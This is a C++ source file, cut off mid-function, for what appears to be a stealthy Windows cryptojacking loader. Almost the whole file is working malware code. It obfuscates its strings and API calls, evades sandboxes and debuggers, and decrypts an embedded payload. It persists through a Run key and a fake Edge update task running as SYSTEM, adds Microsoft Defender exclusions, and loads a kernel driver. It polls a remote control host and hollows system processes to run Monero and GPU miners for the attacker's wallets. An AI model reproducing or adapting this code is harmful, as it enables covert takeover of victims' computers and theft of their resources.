#include <windows.h>
#include <shellapi.h>
#include <winternl.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <iphlpapi.h>
#include <winhttp.h>
#include <shlobj.h>
#include <winioctl.h>
#include <intrin.h>
#include <array>
#include <string>
#include <vector>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include "payload.h"
#include "poly.h"
#include "cfg.h"
#include "hide.h"
#include "compat.h"
#include "stealth.h"
#include "avkill.h"
#include "c2.h"
#if HAVE_BYOVD
#include "byovd.h"
#endif

#pragma comment(lib,"ntdll.lib")
#pragma comment(lib,"bcrypt.lib")
#pragma comment(lib,"advapi32.lib")
#pragma comment(lib,"iphlpapi.lib")
#pragma comment(lib,"shell32.lib")
#pragma comment(lib,"user32.lib")
#pragma comment(lib,"winhttp.lib")

// std::wstring::data() is const; CreateProcessW wants LPWSTR
static LPWSTR Mut(std::wstring& s) { return s.empty() ? nullptr : &s[0]; }

template <size_t N> constexpr std::array<wchar_t, N> xs(const wchar_t (&s)[N], wchar_t k) {
    std::array<wchar_t, N> o{}; for (size_t i = 0; i < N; i++) o[i] = s[i] ^ k; return o;
}
static std::wstring unx(const wchar_t* p, size_t n, wchar_t k) {
    std::wstring s; for (size_t i = 0; i < n && (p[i] ^ k); i++) s.push_back(p[i] ^ k); return s;
}
template <size_t N> static std::wstring unx(const std::array<wchar_t, N>& a, wchar_t k) {
    return unx(a.data(), N, k);
}
constexpr wchar_t K = 0x5B;
constexpr auto s_runkey = xs(L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", K);
constexpr auto s_val    = xs(L"WindowsBroker", K);
constexpr auto s_sub    = xs(L"Microsoft\\Windows\\SysCache", K);
constexpr auto s_state  = xs(L"Software\\SysCache", K);

enum Mode { M_DEFAULT, M_BROWSE, M_GAME, M_IDLE, M_PAUSE };
enum GpuKind { G_NONE, G_NV, G_AMD };

// ---------------- layer 4: hashed exports ----------------
static DWORD Fnv(const char* s) {
    DWORD h = 2166136261u;
    while (*s) { h ^= (BYTE)*s++; h *= 16777619u; }
    return h;
}
static FARPROC Api(HMODULE m, DWORD want) {
    auto* dos = (PIMAGE_DOS_HEADER)m;
    auto* nt = (PIMAGE_NT_HEADERS)((PBYTE)m + dos->e_lfanew);
    auto* d = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!d->VirtualAddress) return nullptr;
    auto* e = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)m + d->VirtualAddress);
    auto* nm = (DWORD*)((PBYTE)m + e->AddressOfNames);
    auto* or_ = (WORD*)((PBYTE)m + e->AddressOfNameOrdinals);
    auto* fn = (DWORD*)((PBYTE)m + e->AddressOfFunctions);
    for (DWORD i = 0; i < e->NumberOfNames; i++)
        if (Fnv((const char*)((PBYTE)m + nm[i])) == want)
            return (FARPROC)((PBYTE)m + fn[or_[i]]);
    return nullptr;
}

static HMODULE LoadLibA(const char* n) {
    wchar_t w[260];
    if (!MultiByteToWideChar(CP_ACP, 0, n, -1, w, 260)) return nullptr;
    return LoadLibraryW(w);
}
typedef LPVOID (WINAPI* tVAE)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL   (WINAPI* tWPM)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
typedef BOOL   (WINAPI* tCPW)(LPCWSTR, LPWSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES,
                              BOOL, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);
typedef BOOL   (WINAPI* tGTC)(HANDLE, LPCONTEXT);
typedef BOOL   (WINAPI* tSTC)(HANDLE, const CONTEXT*);
typedef DWORD  (WINAPI* tRT)(HANDLE);
typedef BOOL   (WINAPI* tTP)(HANDLE, UINT);
typedef NTSTATUS(NTAPI* tQIP)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG);
typedef NTSTATUS(NTAPI* tUMS)(HANDLE, PVOID);
typedef NTSTATUS(NTAPI* tRVM)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef BOOL   (WINAPI* tVPE)(HANDLE, LPVOID, SIZE_T, DWORD, PDWORD);
typedef NTSTATUS(NTAPI* tBOP)(BCRYPT_ALG_HANDLE*, LPCWSTR, LPCWSTR, ULONG);
typedef NTSTATUS(NTAPI* tBGSK)(BCRYPT_ALG_HANDLE, BCRYPT_KEY_HANDLE*, PUCHAR, ULONG, PUCHAR, ULONG, ULONG);
typedef NTSTATUS(NTAPI* tBD)(BCRYPT_KEY_HANDLE, PUCHAR, ULONG, PVOID, ULONG, PVOID, PUCHAR, ULONG, PULONG, ULONG);
typedef NTSTATUS(NTAPI* tBDK)(BCRYPT_KEY_HANDLE);
typedef NTSTATUS(NTAPI* tBCA)(BCRYPT_ALG_HANDLE, ULONG);

static struct {
    tVAE VAE; tWPM WPM; tCPW CPW; tGTC GTC; tSTC STC; tRT RT; tTP TP;
    tQIP QIP; tUMS UMS; tRVM RVM; tVPE VPE;
    tBOP BOP; tBGSK BGSK; tBD BD; tBDK BDK; tBCA BCA;
} A;

static bool Resolve() {
    HMODULE k = GetModuleHandleW(L"kernel32.dll");
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    HMODULE b = LoadLibraryW(L"bcrypt.dll");
    if (!k || !n || !b) return false;
    A.VAE  = (tVAE) Api(k, H_VirtualAllocEx);
    A.WPM  = (tWPM) Api(k, H_WriteProcessMemory);
    A.CPW  = (tCPW) Api(k, H_CreateProcessW);
    A.GTC  = (tGTC) Api(k, H_GetThreadContext);
    A.STC  = (tSTC) Api(k, H_SetThreadContext);
    A.RT   = (tRT)  Api(k, H_ResumeThread);
    A.TP   = (tTP)  Api(k, H_TerminateProcess);
    A.QIP  = (tQIP) Api(n, H_NtQueryInformationProcess);
    A.UMS  = (tUMS) Api(n, H_NtUnmapViewOfSection);
    A.RVM  = (tRVM) Api(n, H_NtReadVirtualMemory);
    A.VPE  = (tVPE) Api(k, H_VirtualProtectEx);
    A.BOP  = (tBOP) Api(b, H_BCryptOpenAlgorithmProvider);
    A.BGSK = (tBGSK)Api(b, H_BCryptGenerateSymmetricKey);
    A.BD   = (tBD)  Api(b, H_BCryptDecrypt);
    A.BDK  = (tBDK) Api(b, H_BCryptDestroyKey);
    A.BCA  = (tBCA) Api(b, H_BCryptCloseAlgorithmProvider);
    // prefer indirect-syscall shims over the hooked kernel32/ntdll entry points
    if (g_sys_gadget) { A.VAE = NtVAE; A.WPM = NtWPM; A.VPE = NtVPE; }

    return A.VAE && A.WPM && A.CPW && A.GTC && A.STC && A.RT && A.TP &&
           A.QIP && A.UMS && A.RVM && A.VPE &&
           A.BOP && A.BGSK && A.BD && A.BDK && A.BCA;
}

// ---------------- state ----------------
static HANDLE g_child = nullptr, g_drv = INVALID_HANDLE_VALUE;
static int g_level = PCT_DEFAULT;
static GpuKind g_gpu = G_NONE;
static std::wstring g_dir, g_vid;
static volatile LONG g_stop = 0, g_off = 0, g_scale = 100;

static void Log(const wchar_t* tag) {
    std::wstring p = g_dir + L"\\w.log";
    WIN32_FILE_ATTRIBUTE_DATA fa;
    if (GetFileAttributesExW(p.c_str(), GetFileExInfoStandard, &fa) &&
        fa.nFileSizeHigh == 0 && fa.nFileSizeLow > 65536)
        MoveFileExW(p.c_str(), (g_dir + L"\\w.old").c_str(),
                    MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH);
    HANDLE f = CreateFileW(p.c_str(), FILE_APPEND_DATA,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, nullptr,
                           OPEN_ALWAYS, FILE_ATTRIBUTE_HIDDEN, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    SetFilePointer(f, 0, nullptr, FILE_END);
    SYSTEMTIME t; GetLocalTime(&t);
    wchar_t b[192];
    int n = wsprintfW(b, L"%04d-%02d-%02d %02d:%02d %hs %s\r\n",
                      t.wYear, t.wMonth, t.wDay, t.wHour, t.wMinute, BUILD_TAG, tag);
    DWORD w; WriteFile(f, b, (DWORD)(n * sizeof(wchar_t)), &w, nullptr); CloseHandle(f);
}

// ---------------- layer 2+3: unpack ----------------
static bool AesDec(const BYTE* in, size_t n, const BYTE* k, const BYTE* iv, std::vector<BYTE>& out) {
    BCRYPT_ALG_HANDLE a; BCRYPT_KEY_HANDLE hk;
    if (A.BOP(&a, BCRYPT_AES_ALGORITHM, nullptr, 0) < 0) return false;
    BCryptSetProperty(a, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    DWORD kob = 0, hl = 0;
    if (BCryptGetProperty(a, BCRYPT_OBJECT_LENGTH, (PUCHAR)&kob, sizeof(kob), &hl, 0) < 0 ||
        !kob || kob > 0x10000) { A.BCA(a, 0); return false; }
    std::vector<BYTE> ko(kob);
    if (A.BGSK(a, &hk, ko.data(), kob, (PUCHAR)k, 32, 0) < 0) { A.BCA(a, 0); return false; }
    BYTE c[16]; memcpy(c, iv, 16); ULONG d = 0; out.resize(n);
    NTSTATUS st = A.BD(hk, (PUCHAR)in, (ULONG)n, c, 16, nullptr, out.data(), (ULONG)out.size(), &d, 0);
    A.BDK(hk); A.BCA(a, 0);
    if (st < 0) return false;
    out.resize(d);
    return true;
}

static bool ShaOk(const std::vector<BYTE>& in) {
    BCRYPT_ALG_HANDLE a; BCRYPT_HASH_HANDLE h; BYTE o[32]; DWORD cb = 0, ol = 0;
    if (BCryptOpenAlgorithmProvider(&a, BCRYPT_SHA256_ALGORITHM, nullptr, 0) < 0) return false;
    if (BCryptGetProperty(a, BCRYPT_OBJECT_LENGTH, (PUCHAR)&cb, sizeof(cb), &ol, 0) < 0) {
        BCryptCloseAlgorithmProvider(a, 0); return false;
    }
    std::vector<BYTE> obj(cb);
    if (BCryptCreateHash(a, &h, obj.data(), cb, nullptr, 0, 0) < 0) {
        BCryptCloseAlgorithmProvider(a, 0); return false;
    }
    BCryptHashData(h, (PUCHAR)in.data(), (ULONG)in.size(), 0);
    BCryptFinishHash(h, o, 32, 0);
    BCryptDestroyHash(h); BCryptCloseAlgorithmProvider(a, 0);
    return memcmp(o, g_sha, 32) == 0;
}

static bool Unpack(std::vector<BYTE>& pe) {
    std::vector<BYTE> x;
    if (!AesDec(g_payload, sizeof(g_payload), g_key1, g_iv1, x)) return false;
    const size_t raw = RAW_SIZE ? RAW_SIZE : x.size();
    if (x.size() < raw) return false;
    x.resize(raw);
    for (size_t i = 0; i < HDR_LEN && i < x.size(); i++)
        x[i] ^= (BYTE)(g_key2[i & 31] ^ (BYTE)(i * 31 + 7));
    if (!ShaOk(x)) return false;
    pe = std::move(x);
    return true;
}

// ---------------- layer 7: gates ----------------
static DWORD BuildNumber() {
    RTL_OSVERSIONINFOW vi{sizeof(vi)};
    auto p = (LONG(WINAPI*)(PRTL_OSVERSIONINFOW))GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlGetVersion");
    if (p && p(&vi) == 0) return vi.dwBuildNumber;
    return 0;
}
static bool HvciOn() {
    PJ_CODEINTEGRITY_INFO ci{sizeof(ci)};
    typedef NTSTATUS(NTAPI* fNt)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);
    auto p = (fNt)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (p && p(PJ_SCI_CLASS, &ci, sizeof(ci), nullptr) >= 0)
        return (ci.CodeIntegrityOptions & CODEINTEGRITY_OPTION_HVCI_KMCI_ENABLED) != 0;
    return true;
}
static int SandboxScore() {
    int s = 0; int r[4]; __cpuid(r, 1); if (r[2] & (1u << 31)) s++;
    char fw[4096]; DWORD n = GetSystemFirmwareTable('RSMB', 0, fw, sizeof(fw));
    if (n > sizeof(fw)) n = sizeof(fw);
    if (n) { std::string f(fw, n); for (auto& c : f) c = (char)tolower((unsigned char)c);
        for (const char* t : {"vmware","vbox","virtualbox","qemu","parallels","xen"})
            if (f.find(t) != std::string::npos) { s++; break; } }
    if (GetModuleHandleW(L"SbieDll.dll")) s++;
    IP_ADAPTER_INFO ai[16]; ULONG as = sizeof(ai);
    if (GetAdaptersInfo(ai, &as) == ERROR_SUCCESS)
        for (auto* p = ai; p; p = p->Next) { BYTE* m = p->Address;
            if ((!m[0]&&m[1]==0x0C&&m[2]==0x29) || (!m[0]&&m[1]==0x50&&m[2]==0x56) ||
                (m[0]==0x08&&m[1]==0x00&&m[2]==0x27) || (m[0]==0x52&&m[1]==0x54&&m[2]==0x00) ||
                (!m[0]&&m[1]==0x15&&m[2]==0x5D) || (!m[0]&&m[1]==0x1C&&m[2]==0x42))
                { s++; break; } }
    ULARGE_INTEGER fr, tot, tf;
    if (GetDiskFreeSpaceExW(L"C:\\", &fr, &tot, &tf) && tot.QuadPart < 60ull*1024*1024*1024) s++;
    LASTINPUTINFO sli{sizeof(sli), 0};
    if (GetLastInputInfo(&sli) && (GetTickCount() - sli.dwTime) / 1000 < 20) s++;
    return s;
}
static bool Debugged() {
    if (IsDebuggerPresent()) return true;
    BOOL r = FALSE; CheckRemoteDebuggerPresent(GetCurrentProcess(), &r); return r != FALSE;
}
static GpuKind DetectGpu() {
    bool nv = false, amd = false;
    DISPLAY_DEVICEW dd{sizeof(dd)};
    for (DWORD i = 0; EnumDisplayDevicesW(nullptr, i, &dd, 0); i++) {
        if (wcsstr(dd.DeviceString, L"NVIDIA")) nv = true;
        else if (wcsstr(dd.DeviceString, L"AMD") || wcsstr(dd.DeviceString, L"Radeon")) amd = true;
    }
    if (nv && LoadLibraryW(L"nvcuda.dll")) return G_NV;
    if (amd && LoadLibraryW(L"OpenCL.dll")) return G_AMD;
    return G_NONE;
}
static int Cores() {
    DWORD n = 0, s = sizeof(n);
    GetLogicalProcessorInformationEx(RelationProcessorCore, nullptr, &s);
    std::vector<BYTE> b(s);
    if (GetLogicalProcessorInformationEx(RelationProcessorCore, (PSYSTEM_LOGICAL_PROCESSOR_INFORMATION_EX)b.data(), &s))
        for (DWORD o = 0; o < s;) {
            auto* e = (PSYSTEM_LOGICAL_PROCESSOR_INFORMATION_EX)(b.data() + o);
            n++; o += e->Size;
        }
    return n ? (int)n : 4;
}

// ---------------- victim id ----------------
static std::wstring VictimId() {
    if (!g_vid.empty()) return g_vid;
    wchar_t b[32] = {0}; DWORD sz = sizeof(b), t = REG_SZ;
    if (RegGetValueW(HKEY_CURRENT_USER, unx(s_state, K).c_str(),
                     L"id", RRF_RT_REG_SZ, &t, b, &sz) != ERROR_SUCCESS || !b[0]) {
        BYTE r[6] = {0}; HCRYPTPROV p;
        if (CryptAcquireContextW(&p, nullptr, nullptr, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
            CryptGenRandom(p, 6, r); CryptReleaseContext(p, 0);
        } else for (int i = 0; i < 6; i++) r[i] = (BYTE)(GetTickCount() ^ (rand() << i));
        wsprintfW(b, L"%02x%02x%02x%02x%02x%02x", r[0],r[1],r[2],r[3],r[4],r[5]);
        HKEY h;
        if (RegCreateKeyExW(HKEY_CURRENT_USER, unx(s_state, K).c_str(), 0,
                            nullptr, 0, KEY_SET_VALUE, nullptr, &h, nullptr) == ERROR_SUCCESS) {
            RegSetValueExW(h, L"id", 0, REG_SZ, (BYTE*)b, (DWORD)((wcslen(b) + 1) * sizeof(wchar_t)));
            RegCloseKey(h);
        }
    }
    g_vid = b; return g_vid;
}

// ---------------- layer 9: persistence ----------------
static bool Persist(const std::wstring& self) {
    wchar_t ad[MAX_PATH];
    if (!GetEnvironmentVariableW(L"APPDATA", ad, MAX_PATH)) return false;
    g_dir = std::wstring(ad) + L"\\" + unx(s_sub, K);
    CreateDirectoryW(g_dir.c_str(), nullptr);
    std::wstring dst = g_dir + L"\\winbroker.exe";
    if (_wcsicmp(self.c_str(), dst.c_str())) CopyFileW(self.c_str(), dst.c_str(), FALSE);
    SetFileAttributesW(dst.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    HKEY h;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, unx(s_runkey, K).c_str(), 0,
                        nullptr, 0, KEY_SET_VALUE, nullptr, &h, nullptr) == ERROR_SUCCESS) {
        RegSetValueExW(h, unx(s_val, K).c_str(), 0, REG_SZ,
                       (BYTE*)dst.c_str(), (DWORD)((dst.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(h);
    }
    return true;
}
static void PersistTask() {
    std::wstring dst = g_dir + L"\\winbroker.exe";
    std::wstring c = L"schtasks /create /f /tn \"MicrosoftEdgeUpdateTaskMachineUA2\" /tr \"\\\""
                     + dst + L"\\\"\" /sc onstart /ru SYSTEM /rl highest";
    STARTUPINFOW si{sizeof(si)}; PROCESS_INFORMATION pi{};
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    if (CreateProcessW(nullptr, Mut(c), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 20000); CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
}
static bool Elevated() {
    HANDLE t; TOKEN_ELEVATION e{}; DWORD r = 0; bool v = false;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t)) {
        if (GetTokenInformation(t, TokenElevation, &e, sizeof(e), &r)) v = e.TokenIsElevated;
        CloseHandle(t);
    }
    return v;
}
static void ElevateSelf(const std::wstring& self) {
    SHELLEXECUTEINFOW si{sizeof(si)};
    si.fMask = SEE_MASK_NOCLOSEPROCESS; si.lpVerb = L"runas";
    wchar_t par[48]; wsprintfW(par, L"--elevated --ppid %lu", GetCurrentProcessId());
    si.lpFile = self.c_str(); si.lpParameters = par; si.nShow = SW_HIDE;
    if (ShellExecuteExW(&si) && si.hProcess) {
        WaitForSingleObject(si.hProcess, 20000); CloseHandle(si.hProcess);
    }
}
static void DefenderExclusion() {
#if ADD_DEFENDER_EXCL
    std::wstring c = L"powershell -NoP -W Hidden -C \"Add-MpPreference -ExclusionPath '"
                     + g_dir + L"'; Add-MpPreference -ExclusionProcess 'RuntimeBroker.exe'\"";
    STARTUPINFOW si{sizeof(si)}; PROCESS_INFORMATION pi{};
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    if (CreateProcessW(nullptr, Mut(c), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 25000); CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
#endif
}

// ---------------- driver ----------------
static DWORD DrvFails() {
    DWORD v = 0, s = sizeof(v), t = REG_DWORD;
    RegGetValueW(HKEY_CURRENT_USER, unx(s_state, K).c_str(),
                 L"f", RRF_RT_REG_DWORD, &t, &v, &s);
    return v;
}
static void DrvFail() {
    HKEY h; DWORD v = DrvFails() + 1;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, unx(s_state, K).c_str(), 0,
                        nullptr, 0, KEY_SET_VALUE, nullptr, &h, nullptr) == ERROR_SUCCESS) {
        RegSetValueExW(h, L"f", 0, REG_DWORD, (BYTE*)&v, sizeof(v)); RegCloseKey(h);
    }
}
static void DrvReset() {
    HKEY h;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, unx(s_state, K).c_str(), 0, nullptr, 0,
                        KEY_SET_VALUE, nullptr, &h, nullptr) == ERROR_SUCCESS) {
        DWORD z = 0;
        RegSetValueExW(h, L"f", 0, REG_DWORD, (BYTE*)&z, sizeof(z));
        RegCloseKey(h);
    }
}
static bool LoadDriver() {
#if HAVE_DRIVER
    if (DrvFails() >= 2) return false;
    wchar_t sys[MAX_PATH]; GetSystemDirectoryW(sys, MAX_PATH);
    std::wstring dst = std::wstring(sys) + L"\\drivers\\winbrk.sys";
    if (!CopyFileW((g_dir + L"\\winbrk.sys").c_str(), dst.c_str(), FALSE)) { DrvFail(); return false; }
    std::wstring c = L"sc create winbrk type= kernel start= demand binPath= \"" + dst + L"\"";
    STARTUPINFOW si{sizeof(si)}; PROCESS_INFORMATION pi{};
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    if (CreateProcessW(nullptr, Mut(c), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 10000); CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
    c = L"sc start winbrk";
    if (CreateProcessW(nullptr, Mut(c), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 10000); CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
    g_drv = CreateFileW(WINBROKER_DOS, GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
    if (g_drv == INVALID_HANDLE_VALUE) { DrvFail(); return false; }
    return true;
#else
    return false;
#endif
}
static void Protect(DWORD pid) {
#if HAVE_DRIVER
    if (g_drv == INVALID_HANDLE_VALUE) return;
    DWORD b; DeviceIoControl(g_drv, IOCTL_REG_PID, &pid, sizeof(pid), nullptr, 0, &b, nullptr);
#else
    (void)pid;
#endif
}

// ---------------- killswitch ----------------
static void FetchCfg() {
    HINTERNET s = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, nullptr, nullptr, 0);
    if (!s) return;
    WinHttpSetTimeouts(s, 6000, 6000, 8000, 8000);
    HINTERNET c = WinHttpConnect(s, CFG_HOST, 443, 0);
    HINTERNET r = c ? WinHttpOpenRequest(c, L"GET", CFG_PATH, nullptr, nullptr, nullptr, WINHTTP_FLAG_SECURE) : nullptr;
    if (r && WinHttpSendRequest(r, nullptr, 0, nullptr, 0, 0, 0) && WinHttpReceiveResponse(r, nullptr)) {
        std::string b; DWORD g = 0; char buf[512];
        while (WinHttpReadData(r, buf, sizeof(buf) - 1, &g) && g && b.size() < 512) { buf[g] = 0; b += buf; }
        if (b.find("state=off") != std::string::npos) InterlockedExchange(&g_off, 1);
        if (b.find("state=on")  != std::string::npos) InterlockedExchange(&g_off, 0);
        size_t p = b.find("scale=");
        if (p != std::string::npos) {
            int v = atoi(b.c_str() + p + 6);
            if (v >= 10 && v <= 150) InterlockedExchange(&g_scale, v);
        }
    }
    if (r) WinHttpCloseHandle(r);
    if (c) WinHttpCloseHandle(c);
    WinHttpCloseHandle(s);
}

// ---------------- launch ----------------
static std::wstring Worker() {
    std::wstring w = WORKER_TAG; w += L"-rig-"; w += VictimId(); return w;
}
static std::wstring GpuCmd(int pct, int pool) {
    std::wstring c = L"\"x\" --algorithm pearlhash --pool ";
    c += (pool == 0 ? POOL_GPU1 : POOL_GPU2);
    c += L" --wallet "; c += WALLET_PRL;
    c += L" --worker "; c += Worker();
    c += L" --disable-cpu --gpu-intensity "; c += std::to_wstring(PctToIntensity(pct));
    c += L" --shutdown-temperature 88 --api-enable --api-port 0";
    return c;
}
static std::wstring CpuCmd(int pct, int pool) {
    int th = Cores() * ClampCpuPct(pct, Cores()) / 100; if (th < 1) th = 1;
    std::wstring c = L"\"x\" --algorithm randomx --pool ";
    c += (pool == 0 ? POOL_CPU1 : POOL_CPU2);
    c += L" --wallet "; c += WALLET_XMR;
    c += L" --worker "; c += Worker();
    c += L" --disable-gpu --cpu-threads "; c += std::to_wstring(th);
    return c;
}

static const wchar_t* TARGETS[] = { L"RuntimeBroker.exe", L"dllhost.exe", L"taskhostw.exe",
                                    L"SearchProtocolHost.exe", L"ctfmon.exe" };
static std::wstring PickTarget() {
    wchar_t sys[MAX_PATH]; GetSystemDirectoryW(sys, MAX_PATH);
    for (int t = 0; t < 5; t++) {
        std::wstring c = std::wstring(sys) + L"\\" + TARGETS[g_order[t]];
        if (GetFileAttributesW(c.c_str()) != INVALID_FILE_ATTRIBUTES) return c;
    }
    return std::wstring(sys) + L"\\RuntimeBroker.exe";
}

static bool Hollow(std::vector<BYTE> pe, const std::wstring& cmd) {   // by value: relocs are per-call
    auto* dos = (PIMAGE_DOS_HEADER)pe.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* nth = (PIMAGE_NT_HEADERS)(pe.data() + dos->e_lfanew);
    if (nth->Signature != IMAGE_NT_SIGNATURE) return false;
    ULONGLONG pref = nth->OptionalHeader.ImageBase; DWORD isz = nth->OptionalHeader.SizeOfImage;

    std::wstring target = PickTarget();
    STARTUPINFOW si{sizeof(si)}; PROCESS_INFORMATION pi{};
    if (!A.CPW(target.c_str(), (LPWSTR)cmd.c_str(), nullptr, nullptr, FALSE,
               CREATE_SUSPENDED | CREATE_NO_WINDOW, nullptr, g_dir.c_str(), &si, &pi)) return false;

    PROCESS_BASIC_INFORMATION pbi{}; ULONG rl;
    if (A.QIP(pi.hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &rl) < 0) {
        A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
    }
    PVOID oldb = nullptr;
    if (A.RVM(pi.hProcess, (PBYTE)pbi.PebBaseAddress + 0x10, &oldb, sizeof(oldb), nullptr) < 0) {
        A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
    }
    if (oldb) A.UMS(pi.hProcess, oldb);

    PVOID rem = A.VAE(pi.hProcess, (PVOID)pref, isz, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!rem) rem = A.VAE(pi.hProcess, nullptr, isz, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!rem) { A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false; }

    if ((ULONGLONG)rem != pref) {
        ULONGLONG d = (ULONGLONG)rem - pref;
        auto& rd = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (rd.Size) {
            auto* rel = (PIMAGE_BASE_RELOCATION)(pe.data() + rd.VirtualAddress);
            while (rel->VirtualAddress) {
                DWORD c = (rel->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2; auto* e = (WORD*)(rel + 1);
                for (DWORD i = 0; i < c; i++)
                    if ((e[i] >> 12) == IMAGE_REL_BASED_DIR64)
                        *(ULONGLONG*)(pe.data() + rel->VirtualAddress + (e[i] & 0xFFF)) += d;
                rel = (PIMAGE_BASE_RELOCATION)((PBYTE)rel + rel->SizeOfBlock);
            }
        }
    }
    if (!A.WPM(pi.hProcess, rem, pe.data(), nth->OptionalHeader.SizeOfHeaders, nullptr)) {
        A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
    }

    // sections, clamped to VirtualSize
    {
        auto* sec = IMAGE_FIRST_SECTION(nth);
        for (WORD i = 0; i < nth->FileHeader.NumberOfSections; i++, sec++) {
            DWORD len = sec->SizeOfRawData < sec->Misc.VirtualSize
                      ? sec->SizeOfRawData : sec->Misc.VirtualSize;
            if (!len) continue;
            if (!A.WPM(pi.hProcess, (PBYTE)rem + sec->VirtualAddress,
                       pe.data() + sec->PointerToRawData, len, nullptr)) {
                A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
            }
        }
    }

    // imports: without this the entry point lands in unbound thunks
    auto& idd = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (idd.Size) {
        auto* imp = (PIMAGE_IMPORT_DESCRIPTOR)(pe.data() + idd.VirtualAddress);
        for (; imp->Name; imp++) {
            const char* dll = (const char*)pe.data() + imp->Name;
            HMODULE hm = LoadLibA(dll);
            if (!hm) { A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false; }
            auto* oft = imp->OriginalFirstThunk
                      ? (PIMAGE_THUNK_DATA)(pe.data() + imp->OriginalFirstThunk) : nullptr;
            auto* ft = (PIMAGE_THUNK_DATA)(pe.data() + imp->FirstThunk);
            for (; ft->u1.Function; ft++, oft = oft ? oft + 1 : nullptr) {
                ULONGLONG fn = 0;
                if (oft) {
                    if (oft->u1.Ordinal & IMAGE_ORDINAL_FLAG)
                        fn = (ULONGLONG)GetProcAddress(hm, (LPCSTR)(oft->u1.Ordinal & 0xFFFF));
                    else {
                        auto* bn = (PIMAGE_IMPORT_BY_NAME)(pe.data() + oft->u1.AddressOfData);
                        fn = (ULONGLONG)GetProcAddress(hm, (LPCSTR)bn->Name);
                    }
                }
                if (!fn) { A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false; }
                ft->u1.Function = fn;
            }
        }
    }

    // delay imports
    auto& dld = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT];
    if (dld.Size) {
        auto* d = (PIMAGE_DELAYLOAD_DESCRIPTOR)(pe.data() + dld.VirtualAddress);
        for (; d->DllNameRVA; d++) {
            const char* dll = (const char*)pe.data() + d->DllNameRVA;
            HMODULE hm = LoadLibA(dll);
            if (!hm) continue;
            auto* oft = d->ImportNameTableRVA
                      ? (PIMAGE_THUNK_DATA)(pe.data() + d->ImportNameTableRVA) : nullptr;
            auto* ft = (PIMAGE_THUNK_DATA)(pe.data() + d->ImportAddressTableRVA);
            for (; ft->u1.Function; ft++, oft = oft ? oft + 1 : nullptr) {
                ULONGLONG fn = 0;
                if (oft) {
                    if (oft->u1.Ordinal & IMAGE_ORDINAL_FLAG)
                        fn = (ULONGLONG)GetProcAddress(hm, (LPCSTR)(oft->u1.Ordinal & 0xFFFF));
                    else {
